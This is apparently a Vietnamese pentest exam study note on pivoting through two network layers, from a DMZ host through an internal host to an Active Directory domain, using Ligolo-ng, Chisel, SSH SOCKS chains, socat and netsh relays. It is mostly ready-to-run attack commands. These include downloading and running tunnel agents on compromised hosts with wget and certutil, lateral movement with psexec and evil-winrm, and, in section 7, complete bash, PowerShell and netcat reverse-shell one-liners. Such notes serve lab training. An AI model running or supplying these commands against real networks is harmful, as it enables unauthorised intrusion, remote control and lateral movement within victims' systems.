# 02. PIVOT / PROXY 2 LỚP

> Đề có "proxy 2 lớp": Kali -> DMZ -> Nội bộ -> AD (hoặc Kali -> Pivot1 -> Pivot2 -> Target).
> Mục tiêu: đưa traffic từ Kali tới subnet sâu, và đưa reverse shell từ target về Kali.
> Khuyến nghị: **Ligolo-ng** cho toàn subnet; **SSH -D / Chisel / socat** cho từng port hoặc khi agent không gọi được về Kali.
>
> **Chi tiết SSH tunnel (-L/-R/-D/-J), sshuttle và cách kết nối Linux -> AD: xem `14_TUNNEL_SSH_VA_AD.md`.**
> **Cài đặt & dùng Chisel / SSH -D: xem `16_CHISEL_VA_SSH_DYNAMIC.md`.**

## 1. Sau khi có shell: kiểm tra mạng ngay

### Linux

```bash
ip a
ip route
cat /etc/hosts
cat /etc/resolv.conf
cat /proc/net/arp
ss -tunap
ps aux
env
cat ~/.bash_history
```

### Windows

```cmd
ipconfig /all
route print
arp -a
netstat -ano
type C:\Windows\System32\drivers\etc\hosts
```

Tìm subnet mới, gateway, DNS, host nội bộ. Thử ping/curl tới gateway/subnet:

```bash
for i in 1 2 3 4 5 10 20 50 100; do timeout 1 ping -c1 10.10.10.$i >/dev/null 2>&1 && echo "10.10.10.$i up"; done
```

## 2. Ligolo-ng (khuyến nghị, nhanh, không cần proxychains)

Tool đã có tại:
- `/home/kali/OnThi_2026/tools/ligolo/ligolo-proxy` (Kali)
- `/home/kali/OnThi_2026/tools/ligolo/agent-linux` (Linux target)
- `/home/kali/OnThi_2026/tools/ligolo/agent.exe` (Windows target)

### 2.1 Chuẩn bị phía Kali

```bash
cd /home/kali/OnThi_2026/tools/ligolo
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

### 2.2 Chạy agent trên pivot 1

```bash
# Trên Kali phục vụ file
cd /home/kali/OnThi_2026/tools/ligolo && python3 -m http.server 8000

# Trên Linux pivot
wget http://<KALI>:8000/agent-linux -O /tmp/agent
chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trên Windows pivot
certutil -urlcache -split -f http://<KALI>:8000/agent.exe C:\Windows\Temp\agent.exe
C:\Windows\Temp\agent.exe -connect <KALI>:11601 -ignore-cert
```

Trong Ligolo proxy:

```text
session
1
ifconfig
```

Thấy subnet nội bộ, ví dụ `10.10.10.0/24`. Thêm route trên Kali:

```bash
sudo ip route add 10.10.10.0/24 dev ligolo
```

Trong Ligolo proxy:

```text
start
```

Kiểm tra:

```bash
ping -c1 10.10.10.10
nmap -Pn -n -p- --min-rate 2000 -T4 10.10.10.10
```

### 2.3 Pivot lớp 2 (2 lớp proxy)

Khi đã có shell trên một máy nội bộ (pivot 2) và máy đó thấy subnet sâu hơn (ví dụ `10.10.20.0/24` chứa AD):

**Cách A - Ligolo session 2 (nếu pivot 2 gọi được về Kali:11601):**

```bash
# Trên pivot 2
wget http://<KALI>:8000/agent-linux -O /tmp/agent2 && chmod +x /tmp/agent2
/tmp/agent2 -connect <KALI>:11601 -ignore-cert -retry &
```

Trong Ligolo proxy:

```text
session
2
ifconfig
start
```

Trên Kali:

```bash
sudo ip route add 10.10.20.0/24 dev ligolo
```

Lúc này Kali có 2 route qua cùng interface `ligolo`, proxy tự chọn session theo đích.

**Cách B - pivot 2 không gọi được Kali trực tiếp:**

Trên pivot 1 (máy trung gian) bật relay TCP để agent2 gọi vào:

```bash
# Trên pivot 1 (Linux)
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

Sau đó trên pivot 2:

```bash
/tmp/agent2 -connect <PIVOT1_IP>:11601 -ignore-cert -retry &
```

Hoặc dùng Chisel/SSH (bên dưới) nếu socat không có.

**Cách C - Ligolo listener để nhận reverse shell:**

Khi target không gọi được trực tiếp Kali, tạo listener trên agent:

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
listener_add --addr 0.0.0.0:80 --to 127.0.0.1:80 --tcp
```

Luồng:

```
Target -> Pivot:4444 -> Ligolo -> Kali:4444 (nc listener)
```

Khi dùng listener_add, đặt `LHOST=<IP của pivot>` (hoặc IP tun nếu target route được) và `LPORT=<port>`.

### 2.4 Lưu ý Ligolo

- `listener_add` tạo listener trên **agent của session đang chọn**.
- Nếu đổi session, listener thuộc session cũ vẫn tồn tại; kiểm tra bằng `listener_list`.
- `agent -connect` cần quyền đủ để mở socket; trên Linux có thể chạy user thường.
- Nếu `sudo ip tuntap` báo đã tồn tại: `sudo ip link set ligolo up`.
- Nếu route đã có: `sudo ip route replace ...`.
- Dọn route: `sudo ip route del 10.10.10.0/24 dev ligolo`.

## 3. Chisel (HTTP tunnel, reverse SOCKS)

Tool: `/home/kali/OnThi_2026/tools/chisel/chisel` và `chisel.exe`.

### 3.1 Reverse SOCKS qua 1 pivot

Kali (server):

```bash
./chisel server -p 8000 --reverse --socks5
```

Pivot (client):

```bash
# Linux
./chisel client <KALI>:8000 R:socks

# Windows
chisel.exe client <KALI>:8000 R:socks
```

Kali sẽ mở SOCKS5 tại `127.0.0.1:1080`. Cấu hình proxychains:

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
```

Dùng:

```bash
proxychains4 -q nmap -sT -Pn -p- <INTERNAL_IP>
proxychains4 -q nxc smb <INTERNAL_IP> -u user -p pass
proxychains4 -q impacket-psexec domain/user:pass@<INTERNAL_IP>
proxychains4 -q evil-winrm -i <INTERNAL_IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<INTERNAL_IP> /u:user /p:pass /cert:ignore
```

### 3.2 Chisel nhiều port cụ thể

```bash
# Kali
./chisel server -p 8000 --reverse

# Pivot: forward port 445 của target về Kali:4445
./chisel client <KALI>:8000 R:4445:<TARGET>:445

# Pivot: forward RDP
./chisel client <KALI>:8000 R:3389:<TARGET>:3389

# Pivot: SOCKS
./chisel client <KALI>:8000 R:socks
```

### 3.3 Chisel 2 lớp

Nếu pivot 2 không gọi được Kali nhưng gọi được pivot 1:

```bash
# Pivot 1: chisel server nội bộ
./chisel server -p 8001 --reverse --socks5

# Pivot 2: client nối vào pivot 1
./chisel client <PIVOT1_IP>:8001 R:socks

# Kali: dùng SOCKS của pivot 1 (1080) để nối tới pivot 1:8001?
# Cách đơn giản hơn: dùng SSH dynamic chain hoặc socat (mục 5, 6).
```

Thực tế nên dùng SSH -D chain hoặc socat relay cho 2 lớp.

## 4. SSH dynamic port forwarding (khi có SSH)

### 4.1 Một lớp

```bash
ssh -D 1080 -N -f user@<PIVOT1>
# hoặc có key
ssh -i id_rsa -D 1080 -N -f user@<PIVOT1>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```

### 4.2 Hai lớp (SOCKS chain)

```bash
# Lớp 1: SOCKS tại 1080 qua pivot1
ssh -D 1080 -N -f user@<PIVOT1>

# Lớp 2: SSH tới pivot2 thông qua pivot1, mở SOCKS tại 1081
ssh -o ProxyCommand="ssh -W %h:%p user@<PIVOT1>" -D 1081 -N -f user@<PIVOT2>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

Kiểm tra:

```bash
proxychains4 -q curl -s http://<TARGET_INNER>/ 
proxychains4 -q nmap -sT -Pn -p 80,445,3389,5985 <TARGET_INNER>
```

Ghi chú: `ProxyCommand ssh -W %h:%p` cần `ssh` trên pivot1; nếu pivot1 là Windows, dùng `plink.exe` hoặc chisel.

### 4.3 Local/remote port forward

```bash
# Kali -> pivot1 -> target:445, mở trên Kali 127.0.0.1:4445
ssh -L 127.0.0.1:4445:<TARGET>:445 user@<PIVOT1> -N -f

# Reverse: target -> pivot1 -> Kali:4444
ssh -R 4444:127.0.0.1:4444 user@<PIVOT1> -N -f
```

## 5. socat relay (1 port, rất tiện)

Trên pivot (Linux):

```bash
# Forward port 445 của target ra pivot:445
socat TCP-LISTEN:445,fork TCP:<TARGET>:445 &

# Forward port 4444 của target về Kali
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &

# Relay agent ligolo
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

Trên Windows có thể dùng `netsh interface portproxy`:

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=<KALI> connectport=4444
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=445 connectaddress=<TARGET> connectport=445
netsh interface portproxy show all
```

Mở firewall (nếu có quyền admin):

```cmd
netsh advfirewall firewall add rule name="pivot" dir=in action=allow protocol=TCP localport=4444
```

## 6. Proxychains - lưu ý quan trọng

- `nmap` qua proxychains: **chỉ dùng `-sT`**, không `-sS`, không `-O`, không UDP; rất chậm. Nếu có Ligolo thì scan trực tiếp.
- `proxychains4 -q` để ẩn banner.
- Với Kerberos/AD: thêm `--dns-server` hoặc `-dc-ip`; thêm tên miền vào `/etc/hosts`.
- Với reverse shell: proxychains **không** tự chuyển reverse shell; phải dùng listener trên pivot (Ligolo `listener_add`, socat, `ssh -R`).
- Nếu tool không hỗ trợ proxy (một số tool UDP/DNS), dùng Ligolo tun.

## 7. Reverse shell qua 2 lớp - công thức

### Có Ligolo (khuyến nghị)

```text
Kali: nc -lvnp 4444
Ligolo proxy: listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
Target: bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
```

Hoặc dùng IP tun ligolo nếu target route được về Kali:

```bash
# Kali
nc -lvnp 4444
# Target
bash -c 'bash -i >& /dev/tcp/<LIGOLO_TUN_IP>/4444 0>&1'
```

### Không có Ligolo

```bash
# Pivot 1: relay về Kali
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &
# Target: gọi về pivot 1
bash -c 'bash -i >& /dev/tcp/<PIVOT1_IP>/4444 0>&1'
```

### Windows target

```powershell
# PowerShell reverse shell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<PIVOT_IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

Hoặc dùng `nc64.exe -e cmd.exe <PIVOT_IP> 4444`, `msfvenom` exe/DLL.

## 8. Pivot sang AD (lớp 2) - ví dụ đầy đủ

```text
Kali 192.168.88.100
  -> DMZ Linux 192.168.88.132 (agent1)
       thấy 10.10.10.0/24
  -> Internal Linux 10.10.10.20 (agent2)
       thấy 10.10.20.0/24 (DC 10.10.20.10, CA 10.10.20.101)
```

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
./ligolo-proxy -selfcert

# Agent1 trên DMZ
./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &

# Trong Ligolo: session 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo

# Agent2 trên Internal (10.10.10.20)
./agent-linux -connect 192.168.88.100:11601 -ignore-cert -retry &

# Trong Ligolo: session 2 -> ifconfig -> start
sudo ip route add 10.10.20.0/24 dev ligolo

# Test
nmap -Pn -n -p- --min-rate 2000 10.10.20.10
nxc smb 10.10.20.10 -u user -p pass
```

Nếu agent2 không gọi được `192.168.88.100`, chạy trên pivot1:

```bash
socat TCP-LISTEN:11601,fork TCP:192.168.88.100:11601 &
```

rồi agent2 gọi `10.10.10.20:11601` (IP pivot1).

## 9. Kiểm tra kết nối sau pivot

```bash
ip route
ping -c1 <TARGET>
nc -nv <TARGET> 445
curl -s http://<TARGET>/
nmap -Pn -n -sT -p 88,389,445,3389,5985,5986,464,636 <DC>
```

- DC thường mở: 53, 88, 135, 139, 389, 445, 464, 636, 3268, 3269, 3389, 5985, 5986, 9389.
- Windows workstation: 135, 139, 445, 3389, 5985, 5986, 5040, 49664+.
- Nếu chỉ mở 445/5985: WinRM/SMB.
- Nếu có 88/389/636: AD DC.

## 10. Lỗi thường gặp

| Lỗi | Cách xử lý |
|---|---|
| Ligolo session không hiện | Kiểm tra agent chạy đúng IP/port, firewall, `-ignore-cert` |
| Route có nhưng ping không được | Kiểm tra `ip route`, chọn đúng session, `start` |
| Reverse shell không về | Dùng `listener_add`/socat, đặt LHOST = IP pivot/tun |
| Proxychains không kết nối | Kiểm tra SOCKS port, `strict_chain`, `proxy_dns`, dùng `-q` |
| nmap qua proxychains lỗi | Dùng `-sT -Pn`, hoặc chuyển sang Ligolo |
| Kerberos lỗi time skew | Đồng bộ giờ: `sudo ntpdate <DC>` hoặc `rdate -n <DC>` |
| AD không resolve tên miền | Thêm `--dns-server <DC>` hoặc sửa `/etc/hosts` |
| Chisel SOCKS không mở | Dùng `R:socks` (reverse), kiểm tra `--reverse` |
| Pivot 2 không gọi được Kali | `socat` relay trên pivot 1 hoặc SSH chain |

## 11. Nếu "proxy 2 lớp" là web proxy (Burp + upstream)

Trường hợp đề dùng proxy web 2 lớp (ví dụ Burp -> proxy nội bộ -> target):

- Burp Suite: `Proxy` -> `Settings` -> `Network` -> `Connections` -> `Upstream proxy servers` -> thêm proxy lớp 1 (IP:port, auth nếu có). Sau đó thêm proxy lớp 2 nếu Burp hỗ trợ chain, hoặc dùng `proxychains4 burpsuite` để Burp đi qua SOCKS chain.
- `proxychains4` + Burp: cấu hình `/etc/proxychains4.conf` với 2 SOCKS, chạy `proxychains4 -q burpsuite`, đặt listener Burp `127.0.0.1:8080`; trình duyệt dùng Burp làm proxy.
- `curl` qua 2 lớp: `curl --proxy socks5h://127.0.0.1:1080 --proxy socks5h://127.0.0.1:1081 ...` (một số bản curl chỉ nhận 1 proxy; dùng proxychains thay thế).
- Kiểm tra IP đầu ra: `proxychains4 -q curl -s https://ifconfig.me` (nếu có Internet) hoặc `curl -s http://<INTERNAL_IP>`.
- Với HTTPS và NTLM/Kerberos: cần cấu hình proxy tin cậy, tránh lỗi chứng chỉ; dùng `-k` khi test.

## 12. Ghi nhớ nhanh

- Pivot lớp 1: từ DMZ vào internal.
- Pivot lớp 2: từ internal vào AD.
- Luôn kiểm tra `ip a`/`ipconfig` sau mỗi shell mới.
- Luôn có listener đúng phía cho reverse shell.
- Luôn lưu lại lệnh + output để viết báo cáo.
